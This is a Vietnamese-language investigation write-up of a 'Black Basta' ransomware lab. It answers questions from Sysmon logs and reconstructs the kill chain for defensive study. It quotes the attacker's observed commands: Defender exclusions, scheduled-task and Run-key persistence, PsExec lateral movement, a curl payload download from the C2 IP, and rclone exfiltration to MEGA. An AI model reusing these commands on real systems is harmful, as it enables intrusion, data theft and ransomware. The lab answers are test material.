# Black Basta

## Scenario

A financial employee at OrionTech mistakenly downloaded a ZIP file from an email claiming to be from a trusted vendor. The attachment contained what appeared to be a document, but it initiated a chain of actions that compromised the system and led to a broader network intrusion.

Your objective is to analyze the artifacts left behind, track the attacker’s movements across the environment, and understand the techniques used at each stage of the kill chain.

## Questions

### Initial Access & Execution

#### Q1: An employee downloaded a ZIP archive containing a malicious Excel file. What was the full URL used to download this file?

Tìm Sysmon ID 15:

```jsx
event.code: 15 and winlog.event_data.TargetFilename : *zip*
```

![image.png](image.png)

Có một file được tải từ url http khả nghi: `http://54.93.105.22/Financial%20Records.zip` 

```jsx
event.code: 15 and *Financial Records*
```

![image.png](image%201.png)

Đào sâu hơn chút thì ta thấy kế tiếp sau đó WinRar được dùng để giải nén file `FinancialRecords.exe` ra file `Financial Records.xlsm` ở thư mục `temp` 

![image.png](image%202.png)

#### Q2: After extracting the ZIP archive, the employee opened an Excel file that triggered the execution of malicious Macro. What is the SHA256 of this Excel file?

Tìm id 15:

```jsx
event.code: 15 and  *Financial Records.xlsm*
```

![image.png](image%203.png)

→ `030E7AD9B95892B91A070AC725A77281645F6E75CFC4C88F53DBF448FFFD1E15`

#### Q3: Following the execution of the malicious Excel file, an additional file was created to continue the attack. What is the name of this file?

![image.png](image%204.png)

Khi file Excel ban đầu được chạy, chuỗi execution đầu tiên sinh ra `FBF8DA15.xlsm` - Một file excel được bật macro với nhiều khả năng nó sẽ gọi tới một script `.vbs` , ta có thể mở rộng điều tra từ đây.

![image.png](image%205.png)

Ta sẽ lọc ID 11 với user `FINANCEES\knixon` để xem tiếp theo xuất hiện những file nào, để ý nhất là file `vbs` 

![image.png](image%206.png)

Đúng như dự đoán, file `F6w1S48.vbs` - Nhiều khả năng là macro độc hại được tạo với Image là `powershell.exe`

#### Q4: What is the full file path of the file that was created after the Excel document was opened?

→ `C:\Users\knixon\AppData\Local\Temp\F6w1S48.vbs`

#### Q5: During the early execution stage, a DLL was deployed as part of the attack chain. What is the name of this DLL?

```jsx
event.code: 1 and winlog.event_data.Image : *32.exe*
```

![image.png](image%207.png)

→ `WindowsUpdaterFX.dll`

#### Q6: What was the Process ID of the process that launched the malicious DLL?

→ `8592`

### Persistence & Defense Evasion

#### Q7: To maintain persistence, the attacker created a scheduled task that executes at system logon. What was the name of the scheduled task?

```jsx
event.code: 1 and winlog.event_data.CommandLine : *schtasks*
```

![image.png](image%208.png)

Tiến trình `regsvr32.exe` thông qua module `WindowsUpdaterFX.dll` đã nạp trước đó đã tạo thêm một scheduled task tên `WiindowsUpdate` chạy dưới quyền `NT AUTHORITY\SYSTEM` cùng trường `ONLOGON` để đảm bảo persistence mỗi khi máy reboot, scheduled task này sẽ tự động gọi tiến trình `regsvr32.exe` load lại module độc hại `WindowsUpdaterFX.dll` mà attacker đã deploy trong thư mục `temp` .

Q8: As part of persistence, a registry key was created to ensure the script runs on user logon. What is the full registry key that was added?

Giờ ta đã biết attacker dùng `WindowsUpdaterFX.dll` như một beacon cho execution, tìm ID 1 với `ParentImage=regsvr32.exe` :

```jsx
event.code: 1 and winlog.event_data.ParentImage : *regsvr32.exe*
```

![image.png](image%209.png)

Có 5 CommandLine được mã hóa bằng base64, ta sẽ giải mã hết:

| Timestamp | Command Line |
| --- | --- |
| 15:15:35.434 | `Start-Process $env:LOCALAPPDATA\Temp\Pancake.jpg.exe` |
| 15:15:35.042 | `schtasks /Create /RU "NT AUTHORITY\SYSTEM" /SC ONLOGON /TN "WiindowsUpdate" /TR "C:\Windows\System32\regsvr32.exe /s %%localappdata%%\Temp\WindowsUpdaterFX.dll"` |
| 15:15:35.031 | `$objShell = New-Object -ComObject WScript.Shell; $objShell.RegWrite("HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WindowsUpdater", "wscript.exe %LOCALAPPDATA%/Temp/F6w1S48.vbs", "REG_SZ")` |
| 15:15:35.029 | `Add-MpPreference -ExclusionPath "%LOCALAPPDATA%/Temp"` |
| 15:15:35.027 | `Add-MpPreference -ExclusionPath "%APPDATA%/Microsoft"` |
| 15:15:35.025 | `Add-MpPreference -ExclusionPath "C:\ProgramData\Microsoft\ssh"` |

→ `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WindowsUpdater`

Đầu tiên attacker thêm các đường dẫn thư mục vào exclusion của Windows Defend, đáng chú ý ở đây là thư mục `Temp` chứa các file độc hại ta đã tìm thấy trước đó, còn có cả thư mục `ssh` , có khả năng attacker dùng ssh để remote vào hệ thống.

Sau đó là tạo `WindowsUpdater` trong `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` với giá trị thực thi là `wscript.exe %LOCALAPPDATA%/Temp/F6w1S48.vbs`

Mục đích ở đây là thêm một lớp persitence khác, mỗi khi user đăng nhập vào thì macro độc hại `F6w1S48.vbs` sẽ lại được chạy.

Cuối cùng là thực thi một PE làm giả file jpg bằng phương thực đặt double extension: `Start-Process $env:LOCALAPPDATA\Temp\Pancake.jpg.exe`

#### Q9: To evade detection, the attacker excluded 3 directories from Windows Defender. What are the full paths of the excluded directories?

→ `C:\ProgramData\Microsoft\ssh,  %APPDATA%\Microsoft, %LOCALAPPDATA%\Temp`

### Command and Control (C2)

#### Q10: To establish communication with a remote server, a beacon file was dropped on the system. What was the name of the dropped beacon file?

Ta sẽ pivot thông tin từ file `Pancake.jpg.exe` và tìm ID 7 Image Loaded xem có phát hiện gì không:

```jsx
event.code: 7 and winlog.event_data.Image: *Pancake.jpg.exe*
```

![image.png](image%2010.png)

Ngoài việc `Pancake.jpg.exe` được load thì nó còn load DLL với image là `urlmon.dll` , một module phục vụ xử lý giao thức mạng. Nên ta có thể nghi vấn `Pancake.jpg.exe` chính là C2 Beacon.

![image.png](image%2011.png)

#### Q11: The beacon was used to communicate with the attacker’s Command and Control (C2) infrastructure. What was the IP address used for C2 communication?

![image.png](image%2012.png)

![image.png](image%2013.png)

Có tận 235 lần liên lạc tới `54.93.105.22:80` được ghi lại với Image là beacon `Pancake.jpg.exe` , file Excel độc hại cũng được tải về chính từ url chứa IP này.

### Lateral Movement & Discovery

#### Q12: To move laterally across the network, the attacker deployed a remote execution tool. What tool was used by the attacker to run commands remotely on other systems in the network?

Ta sẽ pivot thêm beacon này thực hiện những process gì:

```jsx
event.code: 1 and winlog.event_data.ParentImage : *Pancake.jpg.exe*
```

![image.png](image%2014.png)

![image.png](image%2015.png)

![image.png](image%2016.png)

![image.png](image%2017.png)

![image.png](image%2018.png)

| Timestamp (Mar 21, 2025) | Command | Hành vi |
| --- | --- | --- |
| 16:53:30.623 | `Remove-Item -Path "C:\Users\swhite\Appdata\Local\Temp\*" -Recurse -Force` | Xóa dữ liệu Temp |
| 16:52:52.454 | `Remove-Item -Path "$env:LOCALAPPDATA\Temp\*" -Recurse -Force` | Xóa dữ liệu Temp |
| 16:49:19.539 | `6as98v.exe` | Thực thi executable |
| 16:47:19.344 | `curl -o "...Temp\6as98v.exe" http://54.93.105.22/6as98v.exe` | Download payload |
| 16:45:19.229 | `bcdedit.exe /set safeboot network` | Cấu hình Safe Mode with Networking |
| 16:42:18.865 | `rclone copy data.zip mega:data` | Exfiltration lên MEGA |
| 16:41:15.102 | `Compress-Archive -Path "C:\clients" -DestinationPath "...rclone...\data.zip" -Force` | Nén dữ liệu |
| 16:37:10.626 | `Expand-Archive -LiteralPath "...rclone-v1.69.1-windows-amd64.zip" -DestinationPath "...Temp"` | Giải nén Rclone |
| 16:36:07.376 | `Expand-Archive -LiteralPath ...rclone-v1.69.1-windows-amd64.zip' -DestinationPath ...Temp` | Giải nén Rclone (cú pháp bất thường) |
| 16:35:06.431 | `curl -o "...rclone-v1.69.1-windows-amd64.zip" https://downloads.rclone.org/v1.69.1/rclone-v1.69.1-windows-amd64.zip` | Download Rclone |
| 16:12:04.747 | `whoami` | User Discovery |
| 16:10:41.744 | `PsExec64.exe \\financees.local -accepteula -s -c -f Pancake.jpg.exe` | Lateral Movement |
| 16:08:31.683 | `PsExec64.exe /accepteula \\10.10.11.170 -u financees.local\swhite -p [REDACTED] hostname` | Remote execution |
| 16:06:21.626 | `PsExec64.exe /accepteula \\10.10.11.170 -u financees.local\swhite -p [REDACTED] whoami` | Remote execution |
| 16:04:20.447 | `rundll32.exe` | Process execution |
| 16:02:20.224 | `dir` | Directory Discovery |
| 15:59:09.985 | `bitsadmin /transfer "d" https://raw.githubusercontent.com/davehardy20/sysinternals/refs/heads/master/PsExec64.exe ...\PsExec64.exe` | Download PsExec |
| 15:43:59.095 | `netscan.exe /hide /range:10.10.11.1-10.10.255.255 /auto:results.xml` | Network Scanning |
| 15:42:49.569 | `Expand-Archive -LiteralPath '...\Netscan.zip' -DestinationPath ...Temp` | Giải nén NetScan |
| 15:37:39.456 | `bitsadmin /transfer "d" http://www.softperfect.com/download/files/netscan_portable.zip ...\Netscan.zip` | Download NetScan |
| 15:31:39.117 | `dir` | Directory Discovery |
| 15:27:28.816 | `bitsadmin /transfer "d" https://www.softperfect.com/download/files/netscan_portable.zip ...\Netscan.zip` | Download NetScan |
| 15:26:22.666 | `bitsadmin /transfer "d" https://www.softperfect.com/download/files/netscan_portable.zip Netscan.zip` | Download NetScan |
| 15:22:46.409 | `net localgroup administrators` | Local Group Discovery |
| 15:21:46.051 | `net group "domain admins" /domain` | Domain Group Discovery |
| 15:20:42.086 | `systeminfo` | System Information Discovery |
| 15:18:41.893 | `ipconfig /all` | Network Configuration Discovery |
| 15:17:41.656 | `whoami` | User Discovery |

**→** `PsExec64.exe` là trong bộ Sysinternals (Microsoft), dùng để thực thi tiến trình và lệnh trên máy tính Windows từ xa hoặc cục bộ mà không cần cài đặt sẵn trên máy đích. 

#### Q13: A deprecated Windows command-line utility was used to download malicious files. What tool was used for this task?

→ `bitsadmin` được dùng để tải `Netscan` , một tool chuyên sâu để scan cấu hình mạng của hệ thống.

#### Q14: To download files on the **`DC01`** the attacker used a legitimate command-line tool. Which tool was used to download files into the machine?

Tìm process trên DC01 với `ParentImage: *Pancake.jpg.exe*`

```jsx
event.code: 1 and agent.hostname: *DC01* and winlog.event_data.ParentImage : *Pancake.jpg.exe*
```

![image.png](image%2019.png)

![image.png](image%2020.png)

Attacker dùng `curl` để tải về `rclone`- một tool thường được attacker dùng cho quá trình exfiltration và đẩy về `MEGA` .

Cuối cùng là tải về một executable `6as98v.exe` , thực thi rồi sau đó xóa dấu vết trong thư mục `temp` giống hành vi ở WS01.

→ `curl`

#### Q15: The attacker scanned the internal network to discover additional targets. What is the full command that was executed for network discovery?

→ `netscan.exe /hide /range:10.10.11.1-10.10.255.255 /auto:results.xml` . Reconnaissance mạng nội bộ, xác định các thiết bị đang hoạt động trong dải `10.10.11.1 – 10.10.255.255` 

#### Q16: A privileged domain account was used to facilitate data exfiltration from the domain controller. Which user account was compromised on **`DC01`**?

Để ý rằng các process trên đều thực hiện trong thư mục của user `swhite` 

![image.png](image%2021.png)

User này chiếm tới 30% lượng tương tác trong DC01, đã bị compromised và dùng để thực thi các hành vi khả nghi trước đó mà ta đã tìm thấy.

### Impact

#### Q17: Toward the end of the attack, a ransomware payload was deployed to encrypt files across the system. What was the name of the file that launched the ransomware?

Ta sẽ pivot từ file `6as98v.exe` được attacker dùng để tải và thực thi ở các giai đoạn cuối của chuỗi thực thi. 

Để xác định đây chính là ransomware payload thì ta sẽ tìm ID 11 xem image này có tạo hay thay đổi file nào không:

![image.png](image%2022.png)

Vậy có thể chắc chắn đây chính là ransomware payload. Ngoài 213 file `readme.txt` - nghi là để tống tiền thì còn tìm được file jpg và ico xuất hiện đầu tiên, có thể là icon của các file bị mã hóa bởi ransomware.

#### Q18: What was the Process ID of the ransomware process?

→ `5792`

#### Q19: The ransomware executed a command to remove shadow copies and prevent system recovery. Which user account executed this command?

```jsx
event.code: 1 and winlog.event_data.ParentImage : *6as98v.exe*
```

![image.png](image%2023.png)

![image.png](image%2024.png)

→ `NT AUTHORITY\SYSTEM`

#### Q20: To inhibit system recovery, the attacker issued a command to delete shadow copies. Which system utility was used to carry out this action?

→ `vssadmin` là công cụ dòng lệnh quản lý Volume Shadow Copy Service (VSS) trên Windows, dùng để liệt kê, thay đổi kích thước hoặc xóa shadow copies, kiểm tra writers/providers và quản lý vùng lưu trữ shadow storage (cần quyền Administrator - ở đây là `NT AUTHORITY\SYSTEM`).

#### Q21: After successful encryption, the ransomware altered the affected files. What file extension was appended to the encrypted files?

→ `.basta`

### Exfiltration & Data Theft

#### Q22: To prepare data for exfiltration, the attacker archived sensitive information into a compressed format. What was the name of the compressed file?

| Timestamp (Mar 21, 2025) | Command | Hành vi |
| --- | --- | --- |
| 16:53:30.623 | `Remove-Item -Path "C:\Users\swhite\Appdata\Local\Temp\*" -Recurse -Force` | Xóa dữ liệu Temp |
| 16:52:52.454 | `Remove-Item -Path "$env:LOCALAPPDATA\Temp\*" -Recurse -Force` | Xóa dữ liệu Temp |
| 16:49:19.539 | `6as98v.exe` | Thực thi executable |
| 16:47:19.344 | `curl -o "...Temp\6as98v.exe" http://54.93.105.22/6as98v.exe` | Download payload |
| 16:45:19.229 | `bcdedit.exe /set safeboot network` | Cấu hình Safe Mode with Networking |
| 16:42:18.865 | `rclone copy data.zip mega:data` | Exfiltration lên MEGA |
| 16:41:15.102 | `Compress-Archive -Path "C:\clients" -DestinationPath "...rclone...\data.zip" -Force` | Nén dữ liệu |
| 16:37:10.626 | `Expand-Archive -LiteralPath "...rclone-v1.69.1-windows-amd64.zip" -DestinationPath "...Temp"` | Giải nén Rclone |
| 16:36:07.376 | `Expand-Archive -LiteralPath ...rclone-v1.69.1-windows-amd64.zip' -DestinationPath ...Temp` | Giải nén Rclone (cú pháp bất thường) |
| 16:35:06.431 | `curl -o "...rclone-v1.69.1-windows-amd64.zip" https://downloads.rclone.org/v1.69.1/rclone-v1.69.1-windows-amd64.zip` | Download Rclone |
| 16:12:04.747 | `whoami` | User Discovery |
| 16:10:41.744 | `PsExec64.exe \\financees.local -accepteula -s -c -f Pancake.jpg.exe` | Lateral Movement |
| 16:08:31.683 | `PsExec64.exe /accepteula \\10.10.11.170 -u financees.local\swhite -p [REDACTED] hostname` | Remote execution |
| 16:06:21.626 | `PsExec64.exe /accepteula \\10.10.11.170 -u financees.local\swhite -p [REDACTED] whoami` | Remote execution |
| 16:04:20.447 | `rundll32.exe` | Process execution |
| 16:02:20.224 | `dir` | Directory Discovery |
| 15:59:09.985 | `bitsadmin /transfer "d" https://raw.githubusercontent.com/davehardy20/sysinternals/refs/heads/master/PsExec64.exe ...\PsExec64.exe` | Download PsExec |
| 15:43:59.095 | `netscan.exe /hide /range:10.10.11.1-10.10.255.255 /auto:results.xml` | Network Scanning |
| 15:42:49.569 | `Expand-Archive -LiteralPath '...\Netscan.zip' -DestinationPath ...Temp` | Giải nén NetScan |
| 15:37:39.456 | `bitsadmin /transfer "d" http://www.softperfect.com/download/files/netscan_portable.zip ...\Netscan.zip` | Download NetScan |
| 15:31:39.117 | `dir` | Directory Discovery |
| 15:27:28.816 | `bitsadmin /transfer "d" https://www.softperfect.com/download/files/netscan_portable.zip ...\Netscan.zip` | Download NetScan |
| 15:26:22.666 | `bitsadmin /transfer "d" https://www.softperfect.com/download/files/netscan_portable.zip Netscan.zip` | Download NetScan |
| 15:22:46.409 | `net localgroup administrators` | Local Group Discovery |
| 15:21:46.051 | `net group "domain admins" /domain` | Domain Group Discovery |
| 15:20:42.086 | `systeminfo` | System Information Discovery |
| 15:18:41.893 | `ipconfig /all` | Network Configuration Discovery |
| 15:17:41.656 | `whoami` | User Discovery |

`rclone copy data.zip mega:data` 

→ `data.zip`

#### Q23: To transmit the stolen data, the attacker utilized a third-party exfiltration tool. What tool was used to exfiltrate the compressed file?

→ `rclone`

#### Q24: The attacker uploaded the stolen data to a cloud-based service. What was the name of the cloud platform used for data exfiltration?

→ `MEGA`

## Tổng quan timeline

| Thời gian (21/03/2025) | Giai đoạn | Diễn biến |
| --- | --- | --- |
| Trước 15:15 | Initial Access | Nhân viên tải `Financial Records.zip` từ `http://54.93.105.22/Financial%20Records.zip`, giải nén bằng WinRAR và mở file Excel có macro `Financial Records.xlsm`. SHA256 của file Excel: `030E7AD9B95892B91A070AC725A77281645F6E75CFC4C88F53DBF448FFFD1E15`. |
| Giai đoạn khởi chạy ban đầu | Execution | Macro tạo `FBF8DA15.xlsm` và script `C:\Users\knixon\AppData\Local\Temp\F6w1S48.vbs`; chuỗi thực thi tiếp tục triển khai `WindowsUpdaterFX.dll` thông qua `regsvr32.exe` |
| 15:15:35 | Persistence & Defense Evasion | PowerShell thêm ba đường dẫn vào danh sách Windows Defender exclusion, tạo Registry Run Value `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WindowsUpdater` để chạy `F6w1S48.vbs`, đồng thời tạo Scheduled Task `WiindowsUpdate` chạy dưới `NT AUTHORITY\SYSTEM` mỗi lần logon. Sau đó khởi chạy `Pancake.jpg.exe` từ thư mục Temp. |
| 15:16:41 | C2 | `Pancake.jpg.exe` load `C:\Windows\System32\urlmon.dll`. Các log mạng được ghi nhận có 235 lần liên lạc tới `54.93.105.22:80`, cùng IP đã host file ZIP ban đầu. |
| 15:17–15:22 | Discovery | Attacker chạy `whoami`, `ipconfig /all`, `systeminfo`, `net group "domain admins" /domain` và `net localgroup administrators` để thu thập thông tin user, cấu hình máy, mạng và nhóm đặc quyền. |
| 15:26–15:43 | Network Discovery | Attacker tải SoftPerfect NetScan bằng `bitsadmin`, giải nén `Netscan.zip` và chạy `netscan.exe /hide /range:10.10.11.1-10.10.255.255 /auto:results.xml` để quét dải mạng nội bộ. |
| 15:59–16:12 | Lateral Movement | Attacker tải `PsExec64.exe`, sau đó dùng PsExec kết nối tới `10.10.11.170` bằng tài khoản `financees.local\swhite` để chạy `hostname` và `whoami`. Tiếp đó, PsExec được dùng với quyền SYSTEM để triển khai `Pancake.jpg.exe` tới `financees.local`. |
| 16:35–16:42 | Collection & Exfiltration | Attacker tải và giải nén Rclone v1.69.1, nén thư mục `C:\clients` thành `data.zip`, rồi chạy `rclone copy data.zip mega:data` để chuyển dữ liệu lên dịch vụ MEGA. |
| 16:45–16:49 | Ransomware Preparation & Execution | Attacker cấu hình `bcdedit.exe /set safeboot network`, tải `6as98v.exe` từ `http://54.93.105.22/6as98v.exe`, sau đó thực thi file này. |
| 16:52–16:53 | Cleanup | Hai lệnh PowerShell xóa nội dung trong thư mục Temp của `swhite`, sử dụng `Remove-Item -Recurse -Force`. |
| Sau khi ransomware được thực thi | Impact | Tiến trình ransomware chạy dưới `NT AUTHORITY\SYSTEM`, sử dụng `vssadmin` để xóa shadow copies và tạo các file `readme.txt`; các file bị mã hóa được gắn phần mở rộng `.basta`. |